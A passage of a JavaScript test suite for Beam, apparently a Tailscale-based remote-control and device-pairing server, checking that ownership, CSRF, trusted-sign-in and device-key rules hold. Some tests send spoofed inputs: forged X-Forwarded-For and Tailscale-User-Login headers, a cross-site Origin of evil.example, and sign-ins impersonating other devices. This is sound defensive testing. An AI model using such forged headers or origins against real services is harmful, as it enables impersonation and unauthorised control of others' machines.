    const r = await pending;
    t.ts.delay = 0;
    assert.equal(r.status, 401, r.body);
    await sleep(200);
    assert.ok(!pcEv.events.some(e => e.event === 'rc-request' && e.data.from === 'rcfresh0001'));
    assert.deepEqual((await t.rc('GET', 'sessions', phone)).json.sessions, []);
    for (const e of [pcEv, watch, tempEv]) e.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control with Tailscale owners: a viewer or PC on another account\'s machine is refused', async () => {
  const t = await rcSetup('rc-owner', { env: { BEAM_TAILSCALE_OWNERS: RC_USER } });
  try {
    const { s, K, pc, status } = t;
    await status(pc, { remoteControl: true });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    const mallory = app(K, 'rcmallory01', 'Mallory PC', 'windows', { ...from(RC_NET.mallory.ip4), 'X-Beam-App-Version': '1.6.0', 'X-Beam-Profile': 'f9f9f9f9f9f9f9f9' });
    await s.req('GET', '/api/me', { headers: mallory });
    let r = await t.start(mallory);
    assert.deepEqual([r.status, r.json.reason], [403, 'not-owner'], 'as a viewer');
    await status(mallory, { remoteControl: true });
    const malloryEv = await openEvents(s.port, mallory, '/api/events?mode=background');
    await malloryEv.wait('hello');
    r = await t.start(t.laptop, 'rcmallory01');
    assert.deepEqual([r.status, r.json.reason], [409, 'not-allowed'], 'as a PC: never tied to its app');
    assert.match(s.out, /Mallory PC turned on "Allow remote control" from the Tailscale account mallory@example\.com, which isn't one of this Beam's owners/);
    assert.equal((await t.start(t.laptop)).status, 201, "an owner's machines still may");
    pcEv.close();
    malloryEv.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control: only the PC ends with "not-listed"; from anyone else it is "stopped"', async () => {
  const t = await rcSetup('rc-notlisted');
  try {
    const { s, pc, laptop, phone, status, rc, start } = t;
    await status(pc, { remoteControl: true });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    const lapEv = await openEvents(s.port, laptop, '/api/events?mode=background');
    for (const e of [pcEv, lapEv]) await e.wait('hello');
    for (const [who, h, reason] of [['the viewer', laptop, 'stopped'], ['a third device', phone, 'stopped'], ['the PC', pc, 'not-listed']]) {
      const id = (await start(laptop)).json.id;
      assert.equal((await rc('POST', `sessions/${id}/end`, h, { reason: 'not-listed' })).status, 204);
      assert.equal((await lapEv.wait('rc-end', d => d.id === id, 1000)).data.reason, reason, who);
    }
    assert.match(s.out, /Robin Laptop's request to control Desktop ended \(not-listed, by Desktop\)/);
    pcEv.close();
    lapEv.close();
  } finally { await t.stop(); }
});

test('1.16 Keyboard and mouse (kind kvm): a 1.12 PC only; kvm never ends a view, a view ends kvm (busy); the same viewer\'s kvm again replaces its own', async () => {
  const t = await rcSetup('rc-kvm');
  try {
    const { s, pc, laptop, phone, other, status, rc } = t;
    await status(pc, { remoteControl: true, locked: false });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    const lapEv = await openEvents(s.port, laptop, '/api/events?mode=background');
    for (const e of [pcEv, lapEv]) await e.wait('hello');
    const kvm = h => rc('POST', 'sessions', h, { device: 'rcdesk00001', kind: 'kvm' });
    const view = h => rc('POST', 'sessions', h, { device: 'rcdesk00001' });
    assert.equal((await rc('POST', 'sessions', laptop, { device: 'rcdesk00001', kind: 'screen' })).status, 400);
    let r = await kvm(laptop);
    assert.deepEqual([r.status, r.json.reason], [409, 'old-app'], 'a 1.6 PC takes no kvm session');
    assert.match(r.json.error, /Desktop needs the Beam app 1\.12\.0 or later/);
    const pc12 = { ...pc, 'X-Beam-App-Version': '1.12.0' }; // (its requests say which app it runs)
    await s.req('GET', '/api/me', { headers: pc12 });
    r = await kvm(laptop);
    assert.equal(r.status, 201, r.body);
    const first = r.json.id;
    assert.equal((await pcEv.wait('rc-request', d => d.id === first, 1000)).data.kind, 'kvm', 'the PC hears which kind');
    assert.deepEqual((await rc('GET', 'sessions', phone)).json.sessions.map(x => [x.id, x.kind]), [[first, 'kvm']]);
    assert.equal((await rc('POST', `sessions/${first}/lease`, pc12)).status, 200);
    // The same viewer's link again: its old session makes way.
    r = await kvm(laptop);
    assert.equal(r.status, 201, r.body);
    const second = r.json.id;
    assert.equal((await lapEv.wait('rc-end', d => d.id === first, 1000)).data.reason, 'stopped');
    // Someone viewing the PC ends the kvm session (busy, by them); a kvm request meanwhile is refused.
    r = await view(phone);
    assert.equal(r.status, 201, r.body);
    const viewing = r.json.id;
    assert.deepEqual((await lapEv.wait('rc-end', d => d.id === second, 1000)).data, { id: second, reason: 'busy', from: 'rcphone0001', by: 'Pixel' });
    r = await kvm(laptop);
    assert.deepEqual([r.status, r.json.reason], [409, 'busy']);
    assert.match(r.json.error, /Desktop is being controlled from Pixel/);
    assert.equal((await rc('POST', `sessions/${viewing}/end`, phone)).status, 204);
    // Another device's kvm doesn't end the laptop's; the laptop's own view does.
    r = await kvm(laptop);
    assert.equal(r.status, 201, r.body);
    const third = r.json.id;
    r = await kvm(other);
    assert.deepEqual([r.status, r.json.reason], [409, 'busy']);
    assert.match(r.json.error, /Desktop is using Robin Laptop's keyboard and mouse/);
    r = await view(laptop);
    assert.equal(r.status, 201, r.body);
    assert.equal((await lapEv.wait('rc-end', d => d.id === third, 1000)).data.reason, 'busy');
    assert.equal((await rc('POST', `sessions/${r.json.id}/end`, laptop)).status, 204);
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('kvm'));
    assert.match(s.out, /Robin Laptop asked to share its keyboard and mouse with Desktop \(from robin-laptop, 100\.64\.91\.2, robin@example\.com\)/);
    assert.match(s.out, /Robin Laptop's keyboard and mouse can reach Desktop/);
    assert.match(s.out, /Robin Laptop's keyboard and mouse stopped reaching Desktop after \d+ s \(stopped, by Robin Laptop\)/);
    assert.match(s.out, /Robin Laptop's request to share its keyboard and mouse with Desktop ended \(busy, by Pixel\)/);
    pcEv.close();
    lapEv.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control ends on sign-out-others ("revoked"), a move and a shutdown ("server")', async () => {
  for (const [label, trigger, reason] of [
    ['sign-out-others', t => post(t.s, '/api/security/sign-out-others', {}, t.phone), 'revoked'],
    ['move', t => post(t.s, '/api/move', { to: 'http://127.0.0.1:8799', force: true }, { Authorization: `Bearer ${t.K}` }), 'server'],
    ['shutdown', t => t.s.req('POST', '/api/admin/shutdown', { headers: { Authorization: `Bearer ${t.K}` } }), 'server'],
  ]) {
    const t = await rcSetup(`rc-${label}`);
    try {
      await t.status(t.pc, { remoteControl: true });
      const pcEv = await openEvents(t.s.port, t.pc, '/api/events?mode=background');
      const lapEv = await openEvents(t.s.port, t.laptop, '/api/events?mode=background');
      for (const e of [pcEv, lapEv]) await e.wait('hello');
      const id = (await t.start(t.laptop)).json.id;
      const r = await trigger(t);
      assert.ok([200, 202].includes(r.status), `${label}: ${r.status} ${r.body}`);
      for (const e of [pcEv, lapEv]) assert.equal((await e.wait('rc-end', d => d.id === id, 2000)).data.reason, reason, label);
      pcEv.close();
      lapEv.close();
    } finally { await t.stop(); }
  }
});

test('1.6 Remote control addresses are the ones the server saw (through tailscale serve, plus whois), never what a client says', async () => {
  const t = await rcSetup('rc-attest');
  try {
    const { s, pc, phone, status, start } = t;
    await status(pc, { remoteControl: true, locked: false });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    // The phone claims other addresses in its body, in a forged X-Forwarded-For hop and a forged Tailscale header.
    const liar = { ...phone, 'X-Forwarded-For': `100.64.91.4, ${RC_NET.phone.ip6}`, 'Tailscale-User-Login': 'mallory@example.com' };
    let r = await s.req('POST', '/api/rc/sessions', { headers: json(liar), body: JSON.stringify({
      device: 'rcdesk00001', ip4: '100.64.66.6', ip6: 'fd7a:115c:a1e0::666', you: { ip4: '100.64.66.6' },
      viewer: { ip4: '100.64.66.6', node: 'evil', user: 'mallory@example.com' }, host: { ip4: '100.64.66.7' },
    }) });
    assert.equal(r.status, 201, r.body);
    assert.deepEqual(r.json.you, { ip4: RC_NET.phone.ip4, ip6: RC_NET.phone.ip6 }, 'the phone came in on its IPv6; whois adds its IPv4');
    assert.deepEqual([r.json.host.ip4, r.json.host.ip6], [RC_NET.pc.ip4, RC_NET.pc.ip6]);
    const asked = (await pcEv.wait('rc-request', d => d.id === r.json.id, 1000)).data;
    assert.deepEqual(asked.viewer, { ip: RC_NET.phone.ip6, ip4: RC_NET.phone.ip4, ip6: RC_NET.phone.ip6, node: 'pixel', user: RC_USER, platform: 'android' });
    await t.rc('POST', `sessions/${r.json.id}/end`, phone);
    // A PC on the server's own machine gets the server's own Tailscale addresses.
    const hostPc = app(t.K, 'rchostpc001', 'Server PC', 'windows', { 'X-Beam-App-Version': '1.6.0', 'X-Beam-Profile': 'fafafafafafafafa' });
    await t.status(hostPc, { remoteControl: true });
    const hostEv = await openEvents(s.port, hostPc, '/api/events?mode=background');
    await hostEv.wait('hello');
    r = await start(t.laptop, 'rchostpc001');
    assert.deepEqual([r.status, r.json.host.ip4, r.json.host.ip6], [201, '100.64.91.100', 'fd7a:115c:a1e0::5b64']);
    assert.equal((await hostEv.wait('rc-request', d => d.id === r.json.id, 1000)).data.viewer.node, 'robin-laptop');
    pcEv.close();
    hostEv.close();
  } finally { await t.stop(); }
});

test('1.6 Remote control from a browser needs same-origin proof (CSRF)', async () => {
  const t = await rcSetup('rc-csrf');
  try {
    const { s, laptop } = t;
    await post(s, '/api/password', { password: 'rc csrf pass' }, laptop);
    const login = await post(s, '/api/login', { secret: 'rc csrf pass', remember: true }, { ...sameOrigin, Cookie: 'beam_device_id=rcbrowse001' });
    assert.equal(login.status, 204);
    const browser = { Cookie: `beam_key=${cookieValue(login)}; beam_device_id=rcbrowse001`, 'Content-Type': 'application/json', ...from('100.64.91.78') };
    for (const route of ['sessions', 'disable', 'sessions/0123456789abcdef/end', 'sessions/0123456789abcdef/signal', 'sessions/0123456789abcdef/lease']) {
      const r = await s.req('POST', `/api/rc/${route}`, { headers: { ...browser, Origin: 'https://evil.example' }, body: '{"device":"rcdesk00001","kind":"restart"}' });
      assert.deepEqual([r.status, r.json?.reason], [403, 'csrf'], route);
    }
    const r = await s.req('POST', '/api/rc/sessions', { headers: { ...browser, ...sameOrigin }, body: '{"device":"rcdesk00001"}' });
    assert.deepEqual([r.status, r.json.reason], [409, 'not-allowed'], 'same-origin gets through (to the next check)');
  } finally { await t.stop(); }
});

test('1.6 Remote control leaves nothing on disk or in the log: no session, SDP, candidate or address it relayed', async () => {
  const t = await rcSetup('rc-private');
  const marks = ['ZQSDPOFFER5511', 'ZQSDPANSWER6622', 'ZQCAND7733', 'ZQUFRAG8844', '100.64.66.66'];
  try {
    const { s, pc, laptop, status, rc, start } = t;
    await status(pc, { remoteControl: true });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    const lapEv = await openEvents(s.port, laptop, '/api/events?mode=background');
    for (const e of [pcEv, lapEv]) await e.wait('hello');
    const id = (await start(laptop)).json.id;
    await rc('POST', `sessions/${id}/lease`, pc);
    await rc('POST', `sessions/${id}/signal`, pc, { kind: 'offer', sdp: `v=0 ${marks[0]}` });
    await rc('POST', `sessions/${id}/signal`, laptop, { kind: 'answer', sdp: `v=0 ${marks[1]}` });
    await rc('POST', `sessions/${id}/signal`, laptop, { kind: 'candidates', candidates: [{ candidate: `candidate:${marks[2]} 1 udp 1 ${marks[4]} 5000 typ host`, sdpMid: '0', sdpMLineIndex: 0, usernameFragment: marks[3] }] });
    await pcEv.wait('rc-signal', d => d.kind === 'candidates', 1000);
    await rc('POST', `sessions/${id}/signal`, laptop, { kind: 'offer', sdp: `v=0 ${marks[0]}` }); // refused (a viewer can't offer)
    await rc('POST', 'disable', laptop, { device: 'rcdesk00001' });
    await s.req('GET', '/api/metrics', { headers: laptop });
    await sleep(500);
    pcEv.close();
    lapEv.close();
    await s.req('POST', '/api/admin/shutdown', { headers: { Authorization: `Bearer ${t.K}` } });
    await s.exited;
    const files = [];
    const walk = dir => { for (const e of fs.readdirSync(dir, { withFileTypes: true })) (e.isDirectory() ? walk(path.join(dir, e.name)) : files.push(path.join(dir, e.name))); };
    walk(s.dir);
    assert.ok(files.some(f => /server\.log$/.test(f)) && files.some(f => /devices\.json$/.test(f)), 'the log and the state files were checked');
    for (const f of files) {
      const text = fs.readFileSync(f).toString('utf8');
      for (const m of [...marks, id]) assert.ok(!text.includes(m), `${m} found in ${path.relative(s.dir, f)}`);
    }
    for (const m of [...marks, id]) assert.ok(!s.out.includes(m), `${m} in the server's output`);
    assert.match(s.out, /Robin Laptop stopped controlling Desktop after \d+ s \(revoked, by Robin Laptop\)/, 'the log still says what happened');
  } finally { await t.stop(); }
});

// ---------------------------------------------------------------- 1.25 trusted sign-ins (security review 2026-10-13)

test('1.25 trusted sign-ins (R-1/R-2): an automatic sign-in naming any app controls no PC, installs no app, sees and shares no phone notification, approves no move, signs nobody out; a link or approval it makes is no way round; a trusted device approves it; a Linux computer never controls', async () => {
  const t = await rcSetup('trust125', { env: { BEAM_TAILSCALE_OWNERS: RC_USER } });
  try {
    const { s, laptop, status } = t;
    await status(t.pc, { remoteControl: true });
    const pcEv = await openEvents(s.port, t.pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    const start = h => s.req('POST', '/api/rc/sessions', { headers: { 'Content-Type': 'application/json', ...h }, body: '{"device":"rcdesk00001"}' });
    // Signed in by Tailscale from the phone's machine, each claiming an app (any app on the phone could do this)
    const auto = async platform => {
      const r = await post(s, '/api/autopair', { client: 'app', name: `Claims ${platform}`, platform }, viaServe(RC_NET.phone.ip4, RC_USER));
      assert.equal(r.status, 200, r.body);
      return r.json;
    };
    const asApp = (j, platform, extra = {}) => ({ Authorization: `Bearer ${j.key}`, 'X-Beam-Device-Id': j.you, 'X-Beam-Platform': platform, 'X-Beam-Profile': 'e5e5e5e5e5e5e5e5', 'X-Beam-App-Version': '1.6.0', ...from(RC_NET.phone.ip4), ...extra });
    const android = await auto('android');
    const droid = asApp(android, 'android');
    let r = await start(droid);
    assert.deepEqual([r.status, r.json?.reason], [403, 'trusted'], `android: ${r.body}`);
    const windows = await auto('windows');
    const win = asApp(windows, 'windows', { 'X-Beam-Device-Key': deviceKey() });
    assert.equal((await s.req('GET', '/api/me', { headers: win })).status, 200); // its new device's key is taken on first use...
    r = await start(win);
    assert.deepEqual([r.status, r.json?.reason], [403, 'trusted'], `windows: ${r.body}`); // ...the sign-in still isn't trusted
    const linux = await auto('linux');
    r = await start(asApp(linux, 'linux'));
    assert.deepEqual([r.status, r.json?.reason], [403, 'linux'], `linux: ${r.body}`);
    // Nor anything else that takes a trusted sign-in.
    const refused = async (label, method, route, body, h = droid) => {
      const res = await s.req(method, route, { headers: json(h), ...(body !== undefined && { body: JSON.stringify(body) }) });
      assert.deepEqual([res.status, res.json?.reason], [403, 'trusted'], `${label}: ${res.body}`);
    };
    await refused('apps', 'POST', '/api/apps', { winget: '7zip.7zip' });
    await refused('turning phone notifications on', 'PUT', '/api/devices/me/settings', { phoneNotifications: true });
    await refused('sharing notifications as a phone', 'PUT', '/api/phone/notifications/k1', { app: 'com.example', title: 'Hi' });
    await refused('the first password', 'POST', '/api/password', { password: 'a password of mine' });
    await refused('signing the others out', 'POST', '/api/security/sign-out-others', {});
    await refused('removing a device', 'DELETE', '/api/devices/rclaptop001');
    await refused('the sites', 'GET', '/api/sites'); // (1.31)
    await refused('adding a site', 'POST', '/api/sites', { url: 'http://pi:8080/' });
    // (1.31) its own reported pages aren't listed: a found site needs a trusted sign-in on that device
    assert.equal((await s.req('PUT', '/api/devices/me/status', { headers: json(win), body: JSON.stringify({ sites: [{ port: 8080, title: 'Totally the bank' }] }) })).status, 204);
    assert.deepEqual((await s.req('GET', '/api/sites', { headers: t.laptop })).json.sites, []);
    await refused('moving Beam', 'POST', '/api/move', { to: 'https://elsewhere.example' });
    await refused('approving a device', 'PUT', `/api/devices/${android.you}/trust`, { trusted: true });
    // (1.25.4, the user's audit of 2026-10-14) nor the owner's tools: a Windows build to every PC (also by turning "one PC
    // first" off), the server's log, a PC's log and history, the backups, the metrics
    await refused('offering a Windows build to every PC', 'POST', '/api/updates/release', {});
    await refused('turning one PC first off', 'PATCH', '/api/settings', { stagedUpdates: false });
    await refused('the server’s log', 'GET', '/api/logs');
    await refused('a PC’s log', 'POST', '/api/devices/rcdesk00001/log', {});
    await refused('a PC’s history', 'GET', '/api/devices/rcdesk00001/history');
    await refused('the backups', 'GET', '/api/backups');
    await refused('a backup now', 'POST', '/api/backups');
    await refused('the metrics', 'GET', '/api/metrics');
    await refused('a PC’s shared folders (1.26)', 'POST', '/api/devices/rcdesk00001/files', {});
    await refused('a copy from them', 'POST', '/api/devices/rcdesk00001/files/copy', { share: 'a1b2c3d4', names: ['a'] });
    // A pairing link it makes signs in nothing trusted (Beam for Linux's window is made that way)...
    const pairKey = (await s.req('GET', '/api/pair', { headers: droid })).json.key;
    const viaLink = await post(s, '/api/login', { secret: pairKey }, { ...sameOrigin, Cookie: 'beam_device_id=rclinkweb01' });
    assert.equal(viaLink.status, 204, viaLink.body);
    r = await start({ Cookie: `beam_key=${cookieValue(viaLink)}; beam_device_id=rclinkweb01`, ...sameOrigin, ...from('100.64.91.90') });
    assert.deepEqual([r.status, r.json?.reason], [403, 'trusted'], 'a link an automatic sign-in made');
    // ...nor does approving its own request; and a move (a full copy of Beam, its key included) it can't approve at all.
    const ask = async purpose => (await post(s, '/api/login-requests', { name: 'Mine', platform: 'web', ...(purpose && { purpose }) }, sameOrigin)).json;
    const own = await ask();
    assert.equal((await post(s, '/api/login-requests/approve', { code: own.code }, droid)).status, 200);
    const got = await s.req('GET', `/api/login-requests/${own.id}`, { headers: { 'X-Beam-Login-Secret': own.secret } });
    r = await start({ Authorization: `Bearer ${got.json.key}`, 'X-Beam-Device-Id': 'rcownreq001', ...from('100.64.91.91') });
    assert.deepEqual([r.status, r.json?.reason], [403, 'trusted'], 'its own approval');
    const move = await ask('move');
    r = await post(s, '/api/login-requests/approve', { code: move.code }, droid);
    assert.deepEqual([r.status, r.json?.reason], [403, 'trusted'], 'a move');
    // A trusted device approves it: it controls PCs now. Taken away: its session ends, and no more.
    r = await s.req('PUT', `/api/devices/${android.you}/trust`, { headers: json(laptop), body: '{"trusted":true}' });
    assert.deepEqual([r.status, r.json?.trusted], [200, true], r.body);
    assert.equal((await s.req('GET', '/api/devices', { headers: laptop })).json.devices.find(d => d.id === android.you).trusted, true);
    assert.equal((await s.req('GET', '/api/me', { headers: droid })).json.auth.trusted, true);
    r = await start(droid);
    assert.equal(r.status, 201, r.body);
    const sid = r.json.id;
    r = await s.req('PUT', `/api/devices/${android.you}/trust`, { headers: json(laptop), body: '{"trusted":false}' });
    assert.deepEqual([r.status, r.json?.trusted], [200, false]);
    await pcEv.wait('rc-end', d => d.id === sid && d.reason === 'revoked');
    assert.equal((await start(droid)).json?.reason, 'trusted');
    // A Linux computer approved may install apps, but never controls.
    assert.equal((await s.req('PUT', `/api/devices/${linux.you}/trust`, { headers: json(laptop), body: '{"trusted":true}' })).status, 200);
    assert.equal((await start(asApp(linux, 'linux'))).json?.reason, 'linux');
    // An automatic sign-in naming the phone's id (the phone has a trusted sign-in) gets a device of its own.
    r = await post(s, '/api/autopair', { client: 'app', deviceId: 'rcphone0001', platform: 'android' }, viaServe(RC_NET.phone.ip4, RC_USER));
    assert.equal(r.status, 200, r.body);
    assert.notEqual(r.json.you, 'rcphone0001');
    await waitFor(() => /that isn't trusted named the device id of Pixel/.test(s.out), 5000); // (its log line can come after the answer)
    // The phone's notifications reach a PC's trusted streams only, not a browser that signed in by Tailscale on that
    // PC (same-machine linking merges it into the PC's device).
    const tsWeb = await post(s, '/api/autopair', { client: 'web' }, { ...sameOrigin, Cookie: 'beam_device_id=rctsweb0002', ...viaServe(RC_NET.laptop.ip4, RC_USER) });
    const tsBrowser = { Cookie: `__Host-beam_key=${hostCookieValue(tsWeb)}; beam_device_id=rctsweb0002`, ...sameOrigin, ...viaServe(RC_NET.laptop.ip4, RC_USER) };
    assert.equal((await s.req('GET', '/api/me', { headers: tsBrowser })).headers['x-beam-you'], 'rclaptop001');
    assert.equal((await s.req('PUT', '/api/devices/rclaptop001/settings', { headers: json(laptop), body: '{"phoneNotifications":true}' })).status, 204);
    const lapEv = await openEvents(s.port, laptop);
    const tsEv = await openEvents(s.port, tsBrowser);
    await Promise.all([lapEv.wait('hello'), tsEv.wait('hello')]);
    r = await s.req('PUT', '/api/phone/notifications/n1', { headers: json(t.phone), body: JSON.stringify({ app: 'com.whatsapp', title: 'Code', text: '123456' }) });
    assert.equal(r.status, 204, r.body);
    await lapEv.wait('notification');
    await sleep(200);
    assert.ok(!tsEv.events.some(e => e.event === 'notification'), 'not to the browser merged into it');
    assert.equal((await s.req('GET', '/api/phone/notifications', { headers: tsBrowser })).json?.reason, 'trusted', 'nor by asking');
    for (const e of [pcEv, lapEv, tsEv]) e.close();
  } finally { await t.stop(); }
});

test('1.25 trusted sign-ins: a session-only sign-out of the others stays session-only; a fast link and Beam’s address take a lasting, trusted sign-in; the first device of a new Beam is trusted', async () => {
  const ts = await fakeTailscale({ whois: { '100.64.70.1': { login: 'ann@example.com', node: 'ann-pc' }, '100.64.70.2': { login: 'ann@example.com', node: 'ann-phone' } } });
  const s = await startServer('trust125b', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket } });
  try {
    // The very first device of a brand-new Beam signs in by Tailscale and is trusted; the next one isn't.
    const first = await post(s, '/api/autopair', { client: 'app', name: 'Ann PC', platform: 'windows' }, viaServe('100.64.70.1', 'ann@example.com'));
    assert.equal(first.status, 200, first.body);
    const annPc = { Authorization: `Bearer ${first.json.key}`, 'X-Beam-Device-Id': first.json.you };
    assert.equal((await s.req('GET', '/api/me', { headers: annPc })).json.auth.trusted, true, 'the first device');
    const second = await post(s, '/api/autopair', { client: 'app', name: 'Ann phone', platform: 'android' }, viaServe('100.64.70.2', 'ann@example.com'));
    assert.equal((await s.req('GET', '/api/me', { headers: { Authorization: `Bearer ${second.json.key}`, 'X-Beam-Device-Id': second.json.you } })).json.auth.trusted, false, 'the next');
    // Beam's address (where pairing links and sign-in codes point) only from a trusted sign-in.
    let r = await s.req('PATCH', '/api/settings', { headers: json({ Authorization: `Bearer ${second.json.key}`, 'X-Beam-Device-Id': second.json.you }), body: '{"publicUrl":"https://somewhere.example"}' });
    assert.deepEqual([r.status, r.json?.reason], [403, 'sign-in'], r.body);
    // A borrowed computer signed in with the password, for this session only, may sign the others out (a stolen phone)
    // and stays a session-only sign-in.
    await post(s, '/api/password', { password: 'ann’s own password' }, annPc);
    const borrowed = await post(s, '/api/login', { secret: 'ann’s own password', remember: false }, { ...sameOrigin, Cookie: 'beam_device_id=annborrow01' });
    assert.equal(borrowed.status, 204, borrowed.body);
    const bc = { Cookie: `beam_key=${cookieValue(borrowed)}; beam_device_id=annborrow01`, ...sameOrigin, ...from('100.64.70.9') };
    r = await s.req('POST', `/api/items/${'0'.repeat(16)}/fastlink`, { headers: json(bc), body: '{}' });
    assert.ok([403, 404].includes(r.status), 'a fast link outlasts the session: not from it');
    r = await post(s, '/api/security/sign-out-others', {}, bc);
    assert.equal(r.status, 200, r.body);
    const setCookie = [].concat(r.headers['set-cookie'] || []).join('\n');
    assert.ok(!/Max-Age=\d/.test(setCookie), `the new cookie ends with the browser: ${setCookie}`);
    const fresh = { Cookie: `beam_key=${cookieValue(r)}; beam_device_id=annborrow01`, ...sameOrigin, ...from('100.64.70.9') };
    assert.deepEqual(pick((await s.req('GET', '/api/me', { headers: fresh })).json.auth, ['session', 'trusted']), { session: true, trusted: true });
  } finally { await s.stop(); await ts.close(); }
});

test('1.25 sign-ins from before trust was kept: what could control PCs stays trusted (the Windows app’s key-bound one, the Android app’s, one made with the password); a browser’s by Tailscale and a Linux computer’s aren’t', async () => {
  const t = await rcSetup('trust-before', { env: { BEAM_TAILSCALE_OWNERS: RC_USER } });
  try {
    const s = t.s;
    const KEY = deviceKey();
    const win = await post(s, '/api/autopair', { client: 'app', name: 'Old Laptop', platform: 'windows' }, viaServe(RC_NET.laptop.ip4, RC_USER));
    const winApp = { Authorization: `Bearer ${win.json.key}`, 'X-Beam-Device-Id': win.json.you, 'X-Beam-Platform': 'windows', 'X-Beam-Profile': 'f6f6f6f6f6f6f6f6', 'X-Beam-Device-Key': KEY, ...from(RC_NET.laptop.ip4) };
    assert.equal((await s.req('GET', '/api/me', { headers: winApp })).status, 200); // (key-bound from here)
    const droid = await post(s, '/api/autopair', { client: 'app', name: 'Old Phone', platform: 'android' }, viaServe(RC_NET.phone.ip4, RC_USER));
    const pi = await post(s, '/api/autopair', { client: 'app', name: 'Old Pi', platform: 'linux' }, viaServe(RC_NET.other.ip4, RC_USER));
    const web = await post(s, '/api/autopair', { client: 'web' }, { ...sameOrigin, Cookie: 'beam_device_id=rcoldweb002', ...viaServe(RC_NET.fresh.ip4, RC_USER) });
    await post(s, '/api/password', { password: 'an old password' }, t.laptop);
    const pw = await post(s, '/api/login', { secret: 'an old password', client: 'app' }, { 'X-Beam-Device-Id': 'rcoldpass01' });
    assert.equal(pw.status, 200, pw.body);
    await sleep(500);
    await s.stop();
    // As 1.24 wrote them: no `trusted`.
    const file = path.join(s.data, 'tokens.json');
    const store = JSON.parse(fs.readFileSync(file, 'utf8'));
    for (const tok of Object.values(store.tokens)) delete tok.trusted;
    fs.writeFileSync(file, JSON.stringify(store));
    t.s = await startServer('trust-before', 8791, { keep: true, env: t.env });
    const trusted = async h => (await t.s.req('GET', '/api/me', { headers: h })).json?.auth?.trusted;
    assert.equal(await trusted(winApp), true, "the Windows app's key-bound sign-in");
    assert.equal(await trusted({ Authorization: `Bearer ${droid.json.key}`, 'X-Beam-Device-Id': droid.json.you }), true, "the Android app's");
    assert.equal(await trusted({ Authorization: `Bearer ${pw.json.key}`, 'X-Beam-Device-Id': 'rcoldpass01' }), true, 'one made with the password');
    assert.equal(await trusted({ Authorization: `Bearer ${pi.json.key}`, 'X-Beam-Device-Id': pi.json.you }), false, "a Linux computer's (only ever controlled)");
    assert.equal(await trusted({ Cookie: `__Host-beam_key=${hostCookieValue(web)}; beam_device_id=rcoldweb002`, ...sameOrigin, ...viaServe(RC_NET.fresh.ip4, RC_USER) }), false, 'a browser signed in by Tailscale');
    assert.match(t.s.out, /Sign-ins from before 1\.25: \d+ trusted/);
  } finally { await t.stop(); }
});

test('1.6 Device keys: trusted on first use from the Windows app\'s own sign-in; then its requests must carry it (403 device-key)', async () => {
  const t = await rcSetup('dk-tofu');
  try {
    const { s, phone } = t;
    const KEY = deviceKey();
    const pair = (await s.req('GET', '/api/pair', { headers: phone })).json.key;
    const shop = { Authorization: `Bearer ${pair}`, 'X-Beam-Device-Id': 'dkshop00001', 'X-Beam-Device': 'Shop Desktop', 'X-Beam-Platform': 'windows', 'X-Beam-Profile': 'abababababababab', 'X-Beam-App-Version': '1.6.0', ...from(RC_NET.shop.ip4) };
    const withKey = (h, k = KEY) => ({ ...h, 'X-Beam-Device-Key': k });
    assert.equal((await s.req('GET', '/api/me', { headers: shop })).status, 200, 'no key yet: fine');
    assert.equal((await s.req('GET', '/api/me', { headers: withKey(shop) })).status, 200, 'the first key is trusted');
    for (const [label, h] of [['no key', shop], ['another key', withKey(shop, deviceKey())], ['a malformed key', withKey(shop, 'short')]]) {
      const r = await s.req('GET', '/api/me', { headers: h });
      assert.deepEqual([r.status, r.json.reason], [403, 'device-key'], label);
    }
    assert.equal((await s.req('GET', '/api/events', { headers: shop })).status, 403, 'the event stream too');
    const master = app(t.K, 'dkshop00001', 'Shop Desktop', 'windows', { 'X-Beam-Profile': 'abababababababab', ...from(RC_NET.shop.ip4) });
    assert.equal((await s.req('GET', '/api/me', { headers: master })).status, 403, 'even with the master key');
    assert.equal((await s.req('GET', '/api/me', { headers: withKey(master) })).status, 200);
    const ev = await openEvents(s.port, withKey(shop));
    await ev.wait('hello');
    ev.close();
    assert.match(s.out, /Shop Desktop's Beam app proves itself with its device key from now on/);
    await sleep(400);
    const file = fs.readFileSync(path.join(s.data, 'devices.json'), 'utf8');
    assert.equal(JSON.parse(file).dkshop00001.keyHash, crypto.createHash('sha256').update(KEY).digest('hex'), 'only its hash is kept');
    assert.ok(!file.includes(KEY) && !fs.readFileSync(path.join(s.data, 'tokens.json'), 'utf8').includes(KEY));
  } finally { await t.stop(); }
});

test('1.6 Device keys: a sign-in naming a keyed device without its key gets a device of its own; one by Tailscale can\'t set a key', async () => {
  const t = await rcSetup('dk-claim', { env: { BEAM_TAILSCALE_OWNERS: RC_USER } });
  try {
    const { s, phone } = t;
    const KEY = deviceKey();
    // Shop's app signs in by Tailscale identity (a new device) and shows its key.
    const own = await post(s, '/api/autopair', { client: 'app', name: 'Shop Desktop', platform: 'windows' }, viaServe(RC_NET.shop.ip4, RC_USER));
    const shopId = own.json.you;
    const shop = { Authorization: `Bearer ${own.json.key}`, 'X-Beam-Device-Id': shopId, 'X-Beam-Platform': 'windows', 'X-Beam-Profile': 'abababababababab', 'X-Beam-Device-Key': KEY, ...from(RC_NET.shop.ip4) };
    assert.equal((await s.req('GET', '/api/me', { headers: shop })).status, 200);
    // A program in the work account signs in by Tailscale identity as the app, naming Shop's id: a device of its own.
    const ts = (body, extra = {}) => post(s, '/api/autopair', { client: 'app', name: 'Shop Desktop', platform: 'windows', ...body }, { ...viaServe(RC_NET.shop.ip4, RC_USER), ...extra });
    let r = await ts({ deviceId: shopId });
    assert.equal(r.status, 200);
    assert.notEqual(r.json.you, shopId, 'Tailscale identity without the key');
    assert.equal((await ts({ deviceId: shopId }, { 'X-Beam-Device-Key': KEY })).json.you, shopId, 'the app itself (with its key) keeps its id');
    // A pairing link, the password and an approved request: the same.
